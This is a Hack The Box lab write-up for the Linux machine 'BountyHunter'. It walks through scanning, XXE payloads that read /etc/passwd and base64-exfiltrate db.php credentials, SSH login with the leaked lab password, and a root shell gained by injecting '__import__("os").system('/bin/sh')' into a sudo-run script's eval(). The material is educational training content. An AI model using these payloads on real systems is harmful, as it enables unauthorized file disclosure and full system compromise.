---
layout: post
title: "Hack The Box: BountyHunter"
box: "BountyHunter"
box_ip: "10.129.95.166"
box_os: "Linux"
box_difficulty: "Easy"
box_image: /assets/images/machines/BountyHunter.png
categories: [hackthebox]
tags: [hackthebox, Vulnerability Assessment, Source Code Analysis, Clear Text Credentials, XXE Injection, Python, Web Site Structure Discovery, Password Spraying, SUDO Exploitation, Python]
---

BountyHunter is an easy Linux machine that uses XML external entity injection to read system files. Being able to read a PHP file where credentials are leaked gives the opportunity to get a foothold on system as development user. A message from John mentions a contract with Skytrain Inc and states about a script that validates tickets. Auditing the source code of the python script reveals that it uses the eval function on ticket code, which can be injected, and as the python script can be run as root with sudo by the development user it is possible to get a root shell.

### Initial Enumeration
At first i did an nmap scan.
```terminal
┌─[anogota@parrot]─[~/HTB/BountyHunter]
└──╼ $sudo nmap -sS -sV -sC -T4 -O 10.129.95.166
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-01 19:27 CET
Nmap scan report for 10.129.95.166
Host is up (0.093s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 d4:4c:f5:79:9a:79:a3:b0:f1:66:25:52:c9:53:1f:e1 (RSA)
|   256 a2:1e:67:61:8d:2f:7a:37:a7:ba:3b:51:08:e8:89:a6 (ECDSA)
|_  256 a5:75:16:d9:69:58:50:4a:14:11:7a:42:c1:b6:23:44 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Bounty Hunters
|_http-server-header: Apache/2.4.41 (Ubuntu)
Device type: general purpose
Running: Linux 5.X
OS CPE: cpe:/o:linux:linux_kernel:5
OS details: Linux 5.0 - 5.14
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
We can see 2 open ports, i also did with a switch -p- that scan all ports but it didn't show anything else, so let's navigate to content discovery.
At first i decide to use a feroxubster to look around, but it didn't showed anything intresting at all.

So i've chosed a gobuster with switch -x and argument .php, and it showed as much more.
```terminal
┌─[anogota@parrot]─[~]
└──╼ $gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://10.129.95.166/ -x .php
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.95.166/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Extensions:              php
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.hta                 (Status: 403) [Size: 278]
/.hta.php             (Status: 403) [Size: 278]
/.htaccess            (Status: 403) [Size: 278]
/.htaccess.php        (Status: 403) [Size: 278]
/.htpasswd            (Status: 403) [Size: 278]
/.htpasswd.php        (Status: 403) [Size: 278]
/.php                 (Status: 403) [Size: 278]
/assets               (Status: 301) [Size: 315] [--> http://10.129.95.166/assets/]
/css                  (Status: 301) [Size: 312] [--> http://10.129.95.166/css/]
/db.php               (Status: 200) [Size: 0]
/index.php            (Status: 200) [Size: 25169]
/index.php            (Status: 200) [Size: 25169]
/js                   (Status: 301) [Size: 311] [--> http://10.129.95.166/js/]
/portal.php           (Status: 200) [Size: 125]
/resources            (Status: 301) [Size: 318] [--> http://10.129.95.166/resources/]
/server-status        (Status: 403) [Size: 278]
```
At first i've navigate to /db.php but the page was blank, then i navigate to /portal.php
At first the page was look like normal

<img width="630" height="222" alt="image" src="https://github.com/user-attachments/assets/8975179d-e1b3-4635-a7ef-87ce7c602e49" />

But i setup a BurpSuite and intercept a trafic.

<img width="1590" height="424" alt="image" src="https://github.com/user-attachments/assets/dce51d7e-f919-4315-b442-5e316d8118fa" />

This look kinda intresting, i thinked that this could be potencialy XXE Injection, so i send it to repeater.
In Repeater we can make some chaning without encoding/decode those things, just insert what we kind in there and applying. 
```bash
<?xml  version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>		
<bugreport>
		<title>321</title>
		<cwe>&xxe;</cwe>
		<cvss>321</cvss>
		<reward>321</reward>
</bugreport>
```
Here's the payload i edite that payload from portswigger academy.
https://portswigger.net/web-security/xxe

Breaking down to payload
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
This defines an entity named xxe. The SYSTEM keyword tells the parser "fetch the value from this URL" Here it points to /etc/passwd on the server filesystem
<stockCheck><productId>&xxe;</productId></stockCheck>
This &xxe; is a reference to the entity. When the parser processes it, it replace &xxe; with the content of /etc/passwd.
```bash
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
development:x:1000:1000:Development:/home/development:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
usbmux:x:112:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
<SNIP>
```

### Gaining Accesss

At first i decide to use hydra on user development, because he have /home directory what it means for me, it is regular user.
But after couple of minutes it ended up without results. But we had db.php.
Apache2 File Structure
```bash
/var/www/
└── html/                         
    ├── index.html                
    ├── index.php
    ├── .htaccess                 
    │
    ├── css/
    │   ├── style.css
    │   └── main.css
    │
    ├── js/
    │   ├── app.js
    │   └── scripts.js
    │
    ├── images/   (lub img/)
    │   ├── logo.png
    │   └── banner.jpg
    │
    ├── assets/
    │   ├── fonts/
    │   └── icons/
    │
    ├── includes/  
    │   └── header.php
    │
    └── uploads/   
```
This should look like typical structure of directorys in Apache.
Okay,now we know that db.php should be store in /var/www/html so we have to rebuild the payload.
```bash
<?xml  version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/db.php"> ]>		
<bugreport>
		<title>321</title>
		<cwe>&xxe;</cwe>
		<cvss>321</cvss>
		<reward>321</reward>
</bugreport>
```
php://filer - is a PHP stream wrapper that lets you apply a filer to a resource as it's begin read, rather than just reading it raw.
convert.base64-encode is the filter beign applied - it tells PHP to base64-encode the contents of the target file before returning them, without base64-encode it could output some erros so it is recomende to use.

<img width="556" height="109" alt="image" src="https://github.com/user-attachments/assets/cae7baaa-7db1-45bf-9f52-651d569795c4" />

Here's the output, we need to now decode that.
these are the attestations following the decode process.
```bash
<?php
// TODO -> Implement login system with the database.
$dbserver = "localhost";
$dbname = "bounty";
$dbusername = "admin";
$dbpassword = "m19RoAU0hP41A1sTsq6K";
$testuser = "test";
?>
```
Because there wasn't any admin in /etc/passwd i decide to check that password with username development in SSH, and it works.
```terminal
┌─[anogota@parrot]─[~]
└──╼ $ssh development@10.129.95.166
development@10.129.95.166's password: 
Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-80-generic x86_64)

development@bountyhunter:~$ cat /home/development/user.txt
3b4d442d0ef5bd57176c8c********
```

### Privilege Escalation

At first, i check sudo -l
```terminal
development@bountyhunter:~$ sudo -l
Matching Defaults entries for development on bountyhunter:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User development may run the following commands on bountyhunter:
    (root) NOPASSWD: /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py
```
And we're ably run that script with root permission.
```bash
development@bountyhunter:~$ cat /opt/skytrain_inc/ticketValidator.py
#Skytrain Inc Ticket Validation System 0.1
#Do not distribute this file.

def load_file(loc):
    if loc.endswith(".md"):
        return open(loc, 'r')
    else:
        print("Wrong file type.")
        exit()

def evaluate(ticketFile):
    #Evaluates a ticket to check for ireggularities.
    code_line = None
    for i,x in enumerate(ticketFile.readlines()):
        if i == 0:
            if not x.startswith("# Skytrain Inc"):
                return False
            continue
        if i == 1:
            if not x.startswith("## Ticket to "):
                return False
            print(f"Destination: {' '.join(x.strip().split(' ')[3:])}")
            continue

        if x.startswith("__Ticket Code:__"):
            code_line = i+1
            continue

        if code_line and i == code_line:
            if not x.startswith("**"):
                return False
            ticketCode = x.replace("**", "").split("+")[0]
            if int(ticketCode) % 7 == 4:
                validationNumber = eval(x.replace("**", ""))
                if validationNumber > 100:
                    return True
                else:
                    return False
    return False

def main():
    fileName = input("Please enter the path to the ticket file.\n")
    ticket = load_file(fileName)
    #DEBUG print(ticket)
    result = evaluate(ticket)
    if (result):
        print("Valid ticket.")
    else:
        print("Invalid ticket.")
    ticket.close

main()
```
We can see that. there is a eval function.
The eval() function evaluates the specified expression, if the expression is a legal Python statement, it will be executed.
At the first thing, we have to create a file with extension .md
We have to meet certain conditions

if not x.startswith("# Skytrain Inc"):
if not x.startswith("## Ticket to "):
if code_line and i == code_line:
            if not x.startswith("**"):
  validationNumber = eval(x.replace("**", ""))
Using those arguments from python script we have to create a file, that should look like that.
I've create that using that blog Exploiting Python’s Eval Function https://medium.com/@nikomanousos123/exploiting-pythons-eval-function-69f8fc4074a1
```bash
# Skytrain Inc
## Ticket to 
__Ticket Code:__
**4+__import__("os").system('/bin/sh')**
```
This __import__("os").system('/bin/sh')** importing functions to execute command in our example it is /bin/sh, to gain a shell as a root.
And shoud ended it up like this.
```terminal
development@bountyhunter:/tmp$ sudo /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py
Please enter the path to the ticket file.
file.md
Destination: 
# id
uid=0(root) gid=0(root) groups=0(root)
```

```terminal
 cat /root/root.txt
93948d1ab81a3ff11046496********
```
  
### Sumary
The box was easy; there weren't that many rabbit holes that we could get stuck in. Our content discovery led us to a webpage where it was XXE Injection, but we also found a db.php in content discovery, and combining those findings, it ended up with the development password. The user development had the privilege to run as root script ticketValidator.py.
I've made a ticket for that script, which was necessary to obtain a root. In the script was a function eval that helped us with it.

<script>
document.addEventListener("DOMContentLoaded", function() {
  const content = document.querySelector('.markdown-body');
  if (!content) return;

  // Automatyczne dane z Front Matter na górze strony
  const boxName = "{{ page.box }}";
  const boxIp = "{{ page.box_ip }}";
  const boxOs = "{{ page.box_os }}";
  const boxDiff = "{{ page.box_difficulty }}";

  if (!boxName) return;

  // 1. Tworzymy kontener dwukolumnowy (Sidebar + Tekst)
  const wrapper = document.createElement('div');
  wrapper.className = 'blog-layout-wrapper';

  // 2. Tworzymy boczny panel (Sidebar)
  const aside = document.createElement('aside');
  aside.className = 'dynamic-sidebar';
  aside.innerHTML = `<h3 class="sidebar-box-title">HTB: ${boxName}</h3>`;
  
  const ul = document.createElement('ul');
  ul.className = 'sidebar-menu';

  // AUTOMATYKA: Łapiemy wszystkie prawdziwe podrozdziały (h2) z Twojego tekstu
  const headings = content.querySelectorAll('h2');
  
  if (headings.length > 0) {
    headings.forEach((heading, index) => {
      // Generujemy bezpieczne ID dla linku, jeśli nagłówek go nie ma
      if (!heading.id) {
        heading.id = 'section-' + index;
      }
      
      const li = document.createElement('li');
      // Pierwszy element dostaje klasę 'active' na start
      li.className = 'sidebar-item' + (index === 0 ? ' active' : '');
      li.innerHTML = `<a href="#${heading.id}">${heading.innerText}</a>`;
      ul.appendChild(li);
    });
  } else {
    // Rezerwowy punkt, gdyby w poście nie było jeszcze żadnych nagłówków h2
    const li = document.createElement('li');
    li.className = 'sidebar-item active';
    li.innerHTML = `<a href="#">overview</a>`;
    ul.appendChild(li);
  }
  aside.appendChild(ul);

  // 3. Kontener na właściwy tekst artykułu
  const articleContainer = document.createElement('div');
  articleContainer.className = 'main-article-content';

  // Przebudowa struktury kodu na stronie
  content.parentNode.insertBefore(wrapper, content);
  wrapper.appendChild(aside);
  wrapper.appendChild(articleContainer);
  articleContainer.appendChild(content);

  // 4. Generowanie paska parametrów pod głównym tytułem (h1)
  const mainTitle = articleContainer.querySelector('h1');
  if (boxIp || boxOs || boxDiff) {
    const metaBar = document.createElement('div');
    metaBar.className = 'post-htb-metadata-bar';

    const osIcon = boxOs && boxOs.toLowerCase() === 'linux' ? '🐧' : '🪟';
    
    metaBar.innerHTML = `
      <div class="meta-bar-item">
        <span class="meta-bar-label">TARGET IP:</span>
        <span class="meta-bar-value target-ip">${boxIp ? boxIp : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">OS:</span>
        <span class="meta-bar-value">${osIcon} ${boxOs ? boxOs : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">DIFFICULTY:</span>
        <span class="meta-bar-value diff-text ${boxDiff ? boxDiff.toLowerCase() : ''}">${boxDiff ? boxDiff : 'N/A'}</span>
      </div>
    `;

    // Wstrzykujemy pasek idealnie pod główny nagłówek h1 (np. Anogota9)
    if (mainTitle) {
      mainTitle.parentNode.insertBefore(metaBar, mainTitle.nextSibling);
    } else {
      content.insertBefore(metaBar, content.firstChild);
    }
  }

  // Automatyczne przełączanie podświetlenia menu podczas przewijania strony (Scroll Spy)
  window.addEventListener('scroll', () => {
    let current = '';
    headings.forEach(heading => {
      const headingTop = heading.getBoundingClientRect().top;
      if (headingTop < 100) {
        current = heading.id;
      }
    });

    if (current) {
      document.querySelectorAll('.sidebar-item').forEach(li => {
        li.classList.remove('active');
        const a = li.querySelector('a');
        if (a && a.getAttribute('href') === `#${current}`) {
          li.classList.add('active');
        }
      });
    }
  });
});
</script>
